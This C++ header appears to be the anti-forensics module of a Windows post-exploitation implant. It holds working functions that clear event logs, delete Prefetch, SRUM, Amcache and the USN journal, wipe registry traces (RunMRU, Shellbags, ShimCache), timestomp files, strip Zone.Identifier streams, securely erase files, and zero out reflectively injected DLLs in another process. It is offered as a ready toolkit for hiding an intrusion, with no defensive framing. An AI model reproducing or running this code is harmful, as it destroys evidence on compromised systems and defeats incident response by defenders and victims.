// Forensics.h - 抹除增强（C++ 版）
#pragma once

#include "../common.h"
#include <winioctl.h>
#include <fstream>
#include <vector>

namespace receipt {

class Forensics {
public:
    // 清除 Windows 事件日志（wevtutil cl）
    static int ClearEventLogs() {
        int cleared = 0;
        FILE* p = _wpopen(L"wevtutil.exe el", L"r");
        if (!p) return 0;

        char line[512];
        std::vector<std::wstring> logs;
        while (fgets(line, sizeof(line), p)) {
            // 转宽字符
            std::string s(line);
            if (s.empty()) continue;
            int len = MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, nullptr, 0);
            std::wstring w(len, L'\0');
            MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, &w[0], len);
            while (!w.empty() && (w.back() == L'\n' || w.back() == L'\r' || w.back() == L'\0')) w.pop_back();
            if (w.empty()) continue;
            if (w.rfind(L"Microsoft-Windows-", 0) == 0) continue;  // 跳过系统运行时日志
            logs.push_back(w);
        }
        _pclose(p);

        for (auto& name : logs) {
            std::wstring cmd = L"wevtutil.exe cl \"" + name + L"\"";
            FILE* cp = _wpopen(cmd.c_str(), L"r");
            if (cp) {
                _pclose(cp);
                cleared++;
            }
        }
        return cleared;
    }

    // 删除 Prefetch 文件
    static int DeletePrefetch() {
        int deleted = 0;
        wchar_t winDir[MAX_PATH] = {0};
        GetWindowsDirectoryW(winDir, MAX_PATH);
        std::wstring dir = std::wstring(winDir) + L"\\Prefetch\\*.pf";

        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW(dir.c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) return 0;
        do {
            std::wstring full = std::wstring(winDir) + L"\\Prefetch\\" + fd.cFileName;
            if (DeleteFileW(full.c_str())) deleted++;
        } while (FindNextFileW(h, &fd));
        FindClose(h);
        return deleted;
    }

    // 清理注册表 RunMRU / TypedPaths 与 Recent 目录
    static bool ClearRegistryTraces() {
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU");
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths");

        wchar_t recent[MAX_PATH] = {0};
        if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_RECENT, nullptr, 0, recent))) {
            std::wstring pattern = std::wstring(recent) + L"\\*";
            WIN32_FIND_DATAW fd;
            HANDLE h = FindFirstFileW(pattern.c_str(), &fd);
            if (h != INVALID_HANDLE_VALUE) {
                do {
                    if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                    std::wstring full = std::wstring(recent) + L"\\" + fd.cFileName;
                    DeleteFileW(full.c_str());
                } while (FindNextFileW(h, &fd));
                FindClose(h);
            }
        }
        return true;
    }

    // 延迟删除（PendingFileRenameOperations）
    static bool DelayedDelete(const std::wstring& path) {
        DWORD attr = GetFileAttributesW(path.c_str());
        if (attr == INVALID_FILE_ATTRIBUTES) return false;

        wchar_t fullPath[MAX_PATH] = {0};
        GetFullPathNameW(path.c_str(), MAX_PATH, fullPath, nullptr);
        std::wstring src = L"\\??\\" + std::wstring(fullPath);

        HKEY key;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager", 0, KEY_READ | KEY_WRITE, &key) != ERROR_SUCCESS)
            return false;

        // 读取现有值
        DWORD type = 0, size = 0;
        RegQueryValueExW(key, L"PendingFileRenameOperations", nullptr, &type, nullptr, &size);
        std::vector<uint8_t> existing(size);
        if (size > 0)
            RegQueryValueExW(key, L"PendingFileRenameOperations", nullptr, &type, existing.data(), &size);

        // 构造新条目：src + \0\0
        size_t srcBytes = (src.size() + 1) * sizeof(wchar_t);
        std::vector<uint8_t> entry(srcBytes + sizeof(wchar_t), 0);
        memcpy(entry.data(), src.c_str(), src.size() * sizeof(wchar_t));

        // 合并
        std::vector<uint8_t> combined;
        size_t existingLen = existing.size();
        while (existingLen >= 4 && existing[existingLen - 1] == 0 && existing[existingLen - 2] == 0)
            existingLen -= 2;
        combined.resize(existingLen + entry.size() + 4, 0);
        if (existingLen > 0) memcpy(combined.data(), existing.data(), existingLen);
        memcpy(combined.data() + existingLen, entry.data(), entry.size());

        LONG result = RegSetValueExW(key, L"PendingFileRenameOperations", 0, REG_MULTI_SZ, combined.data(), static_cast<DWORD>(combined.size()));
        RegCloseKey(key);
        return result == ERROR_SUCCESS;
    }

    // 安全覆写删除（3 次覆写）
    static bool SecureDelete(const std::wstring& path) {
        HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;

        LARGE_INTEGER len{};
        GetFileSizeEx(h, &len);

        uint8_t pattern[4096];
        for (int pass = 0; pass < 3; pass++) {
            memset(pattern, pass == 0 ? 0x00 : (pass == 1 ? 0xFF : 0xAA), sizeof(pattern));
            SetFilePointer(h, 0, nullptr, FILE_BEGIN);
            int64_t remaining = len.QuadPart;
            while (remaining > 0) {
                DWORD n = (remaining < 4096) ? static_cast<DWORD>(remaining) : 4096;
                DWORD written = 0;
                WriteFile(h, pattern, n, &written, nullptr);
                remaining -= n;
            }
            FlushFileBuffers(h);
        }
        CloseHandle(h);
        return DeleteFileW(path.c_str()) != FALSE;
    }

    // 删除 USN Journal
    static bool DeleteUsnJournal(const std::wstring& driveLetter) {
        std::wstring cmd = L"fsutil.exe usn deletejournal /d " + driveLetter + L" /n";
        FILE* p = _wpopen(cmd.c_str(), L"r");
        if (!p) return false;
        int code = _pclose(p);
        return code == 0;
    }

    // 禁用 NTFS LastAccess
    static bool DisableLastAccess() {
        FILE* p = _wpopen(L"fsutil.exe behavior set disablelastaccess 1", L"r");
        if (!p) return false;
        int code = _pclose(p);
        return code == 0;
    }

    // 清除 Zone.Identifier ADS
    static bool RemoveZoneIdentifier(const std::wstring& path) {
        std::wstring adsPath = path + L":Zone.Identifier";
        DeleteFileW(adsPath.c_str());
        return true;  // 无 ADS 也算成功
    }

    // 清理 Shellbag
    static bool ClearShellbags() {
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\BagMRU");
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\Bags");
        return true;
    }

    // 清除 SRUM
    static bool ClearSrum() {
        wchar_t winDir[MAX_PATH] = {0};
        GetWindowsDirectoryW(winDir, MAX_PATH);
        std::wstring sru = std::wstring(winDir) + L"\\System32\\sru\\*.dat";
        bool any = false;
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW(sru.c_str(), &fd);
        if (h != INVALID_HANDLE_VALUE) {
            do {
                std::wstring full = std::wstring(winDir) + L"\\System32\\sru\\" + fd.cFileName;
                if (DeleteFileW(full.c_str())) any = true;
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
        return any;
    }

    // 清除 Amcache
    static bool ClearAmcache() {
        wchar_t winDir[MAX_PATH] = {0};
        GetWindowsDirectoryW(winDir, MAX_PATH);
        std::wstring amcache = std::wstring(winDir) + L"\\AppCompat\\Programs\\Amcache.hve";
        DWORD attr = GetFileAttributesW(amcache.c_str());
        if (attr == INVALID_FILE_ATTRIBUTES) return true;
        return SecureDelete(amcache);
    }

    // 清除 ShimCache
    static bool ClearShimCache() {
        HKEY key;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager", 0, KEY_WRITE, &key) != ERROR_SUCCESS)
            return false;
        LONG result = RegDeleteValueW(key, L"AppCompatCache");
        RegCloseKey(key);
        return result == ERROR_SUCCESS;
    }

    // 时间戳篡改（对齐到参照文件）
    static bool CloneTimestamp(const std::wstring& path, const std::wstring& referencePath) {
        HANDLE ref = CreateFileW(referencePath.c_str(), FILE_READ_ATTRIBUTES, FILE_SHARE_READ | FILE_SHARE_WRITE,
            nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (ref == INVALID_HANDLE_VALUE) return false;

        FILETIME creation, write, access;
        GetFileTime(ref, &creation, &access, &write);
        CloseHandle(ref);

        HANDLE h = CreateFileW(path.c_str(), FILE_WRITE_ATTRIBUTES, FILE_SHARE_READ | FILE_SHARE_WRITE,
            nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        SetFileTime(h, &creation, &access, &write);
        CloseHandle(h);
        return true;
    }

    // ============ setZeroData（文件系统置零抹除） ============
    // 原理：FSCTL_SET_ZERO_DATA 把文件的指定范围标记为零（不实际写盘），文件系统层
    // 实现"清零"，比多次覆写更快且更难恢复（依赖文件系统支持）。
    static bool SetZeroData(const std::wstring& path) {
        HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;

        LARGE_INTEGER size;
        GetFileSizeEx(h, &size);

        FILE_ZERO_DATA_INFORMATION zdi{};
        zdi.FileOffset.QuadPart = 0;
        zdi.BeyondFinalZero.QuadPart = size.QuadPart;

        DWORD ret = 0;
        bool ok = DeviceIoControl(h, FSCTL_SET_ZERO_DATA, &zdi, sizeof(zdi), nullptr, 0, &ret, nullptr) != FALSE;
        CloseHandle(h);
        return ok;
    }

    // ============ RDI 自清理（卸载注入的反射式 DLL） ============
    // 原理：RDI 注入的 DLL 不在模块链表，无法用 FreeLibrary 卸载。需通过 RDI 载荷
    // 自身的清理导出（如 DllMain 的 DLL_PROCESS_DETACH 路径）或覆写其内存。
    // 这里提供"覆写反射式 DLL 内存为零 + 释放内存"的原语。
    static bool RdiSelfCleanup(uint32_t pid, uint64_t imageBase) {
        HANDLE hProc = OpenProcess(PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, pid);
        if (!hProc) return false;

        // 覆写映像头 + 释放（近似清理，真正的 RDI 卸载需载荷配合）
        uint8_t zeros[0x1000] = {0};
        SIZE_T written = 0;
        WriteProcessMemory(hProc, reinterpret_cast<void*>(imageBase), zeros, 0x1000, &written);
        VirtualFreeEx(hProc, reinterpret_cast<void*>(imageBase), 0, MEM_RELEASE);
        CloseHandle(hProc);
        return true;
    }
};

} // namespace receipt
